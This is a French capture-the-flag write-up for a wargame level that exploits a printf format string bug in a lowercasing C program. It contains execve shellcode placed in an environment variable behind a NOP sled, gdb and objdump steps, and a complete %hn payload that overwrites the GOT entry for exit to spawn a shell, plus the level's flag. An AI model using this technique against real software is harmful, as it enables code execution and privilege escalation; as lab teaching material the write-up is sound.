### Lowercasecase we meet again


```c
void main(void)
{
    char buf[100];
    unsigned int i = 0;

    fgets(buf, 100, stdin);

    while (1) {
        if (i >= strlen(buf)) {
            printf(buf);   // format string vulnerability
            exit(0);
        }

        // si caractère majuscule (A-Z), le passer en minuscule
        if (buf[i] > '@' && buf[i] < '[') {
            buf[i] = buf[i] ^ 0x20;
        }

        i++;
    }
}
```

Nous ecrivons dans un buffer, sauf qu'avant que le programme le print de maniere unsafe avec printf, il va lowercase tout les 
characteres de notre string.
Cela nous embetes un peu parce que notre shellcode il a des characteres minuscule dedans !
Heureusement nous pouvons utiliser une strategie que nous n'avions encore jamais utiliser, cacher son shellcode dans son ENV.

```bash
export HACK=$(python -c 'print "\x90"*2000 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"')
```

On cree un bon nopsled afin de pouvoir etre large en visant notre shellcode, puis on le rajoute, cool !
Dans gdb, on peut faire.

```
(gdb) break main
Breakpoint 1 at 0x8048449
(gdb) run
Starting program: /home/users/level05/level05 

Breakpoint 1, 0x08048449 in main ()
(gdb) print (char *) getenv("HACK")
$2 = 0xffffd811
```

Cette addresse ne sera pas exactement celle de la vrai execution sans gdb, puisque gdb rajoute ses variables d'env, mais avec le nospled, cela devrait compenser suffisament.

## Got table overwrite with printf ? Daring today are we

Le reste est des choses que nous avons deja faite, nous allons modifier la GOT table afin que l'entry sur exit ne pointe plus sur exit mais sur notre variable d'environnement


Addresse exit:
```bash
objdump -R ./level05
```
080497e0 R_386_JUMP_SLOT   exit

Argument printf:
```bash
(gdb) break exit
Breakpoint 1 at 0x8048370
(gdb) run
Starting program: /home/users/level05/level05 
AAAABBBB , %1$x, %2$x, %3$x,`%4$x,%5$x,%6$x,%7$x,%8$x,%9$x,%10$x,%11$x,%12$x,%13$x,%14$x,%15$x,%16$x,%17$x,%18$x,%19$x,%20$x`                              aaaabbbb , 64, f7fcfac0, f7ec3add,`ffffd6af,ffffd6ae,0,ffffffff,ffffd734,0,61616161,62626262,25202c20,2c782431,24322520`
```

Les 61 et 62 c'est nos A et B xor,
10 et 11 arguments d'apres printf lui meme !

Ce qui nous donne la commande

```bash
(python -c 'print("\xe0\x97\x04\x08" + "\xe2\x97\x04\x08" + "%55305c" + "%10$hn" + "%10222c" + "%11$hn")'; cat) | ./level05
```
\xe0\x97\x04\x08 et \xe2\x97\x04\x08 sont les deux parties de notre addresse d'exit (080497e0)

Ils seront traites comme le 10 et 11 arguments.
Nous voulons les rempacer par notre addresse de notre shellcode.
0xffffd811

Qui a donc dieux moitier, ffff (65535) et d811 (55313)
Utilisant hn qui permet d'ecrire le nombre de bytes ecris a l'addresse memoire donnes en argument, nous remplacons GOT par notre shellcode et ouvrons notre shell !

flag:
```
h4GtNnaMs2kZFN92ymTr2DcJHAzMfzLW25Ep59mq
```


